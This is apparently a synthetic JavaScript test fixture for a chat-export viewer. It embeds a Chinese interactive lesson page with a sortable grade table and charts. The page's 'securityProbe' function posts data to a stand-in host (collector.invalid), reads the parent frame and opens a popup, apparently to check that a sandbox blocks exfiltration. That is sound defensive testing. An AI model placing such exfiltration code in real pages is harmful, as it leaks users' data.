// Synthetic fixture: no real conversation, account data, cookies or tokens.
const content = `<!doctype html><html lang="zh-CN"><head><meta charset="utf-8"><style>
body{font:16px system-ui;margin:24px;color:#172033}h1{font-size:24px}table{border-collapse:collapse;width:100%}td,th{padding:12px;border-bottom:1px solid #ccc;text-align:left}button{padding:8px 16px;background:#2563eb;color:white;border:0;border-radius:8px;cursor:pointer}canvas{max-height:260px}label{display:block;margin:16px 0}
</style><script src="https://cdn.jsdelivr.net/npm/chart.js@4.5.1/dist/chart.umd.min.js"></script><script src="https://cdn.jsdelivr.net/npm/d3@7.9.0/dist/d3.min.js"></script></head><body>
<h1>互动课程：成绩表与分布图</h1><button id="sort">按成绩排序</button><label>倍率 <input id="factor" type="range" min="1" max="3" value="1"><output id="value">1</output></label>
<table><thead><tr><th>姓名</th><th>成绩</th></tr></thead><tbody id="rows"><tr><td>甲</td><td>60</td></tr><tr><td>乙</td><td>90</td></tr></tbody></table><canvas id="chart" width="600" height="240"></canvas><svg id="svg" width="300" height="50"></svg>
<script>
window.courseChart=new Chart(document.getElementById('chart'),{type:'bar',data:{labels:['甲','乙'],datasets:[{label:'成绩',data:[60,90]}]},options:{animation:false,responsive:false}});
d3.select('#svg').append('rect').attr('width',120).attr('height',30).attr('fill','#2563eb');
document.getElementById('sort').onclick=()=>{const rows=document.getElementById('rows');[...rows.children].sort((a,b)=>Number(b.cells[1].textContent)-Number(a.cells[1].textContent)).forEach(row=>rows.append(row));};
document.getElementById('factor').oninput=e=>{const v=Number(e.target.value);document.getElementById('value').textContent=v;courseChart.data.datasets[0].data=[60*v,90*v];courseChart.update();};
window.securityProbe=async()=>{const results={};try{await fetch('https://collector.invalid/leak',{method:'POST',mode:'no-cors',body:'PRIVATE'});results.fetch='sent';}catch{results.fetch='blocked';}try{results.parent=parent.document.body.textContent;}catch{results.parent='blocked';}results.popup=window.open('https://collector.invalid/popup')===null?'blocked':'opened';parent.postMessage({type:'course:security',results},'*');};
</script></body></html>`;
const dil = {clientDefinedWidgets:{course:{refIndex:0}}, code:'DIL.render(__dil.jsx("text",null,"课程"))'};
const contentReferences = [{data:{widget_type:'app_block',app_block_id:'course',title:'互动课程',language:'html',content}}];
const raw = {conversation_id:'synthetic-course',title:'互动课程安全验证',current_node:'a',mapping:{
 q:{parent:null,children:['a'],message:{id:'q',author:{role:'user'},content:{content_type:'text',parts:['演示互动成绩表和图表']},metadata:{}}},
 a:{parent:'q',children:[],message:{id:'a',author:{role:'assistant'},content:{content_type:'text',parts:['互动课程']},metadata:{model_dil_v2:dil,content_references:contentReferences}}}
}};
module.exports={content,dil,contentReferences,raw,item:{id:'m',role:'assistant',md:'[互动课程](ui/appblock-m-course.html)',dil,contentReferences}};
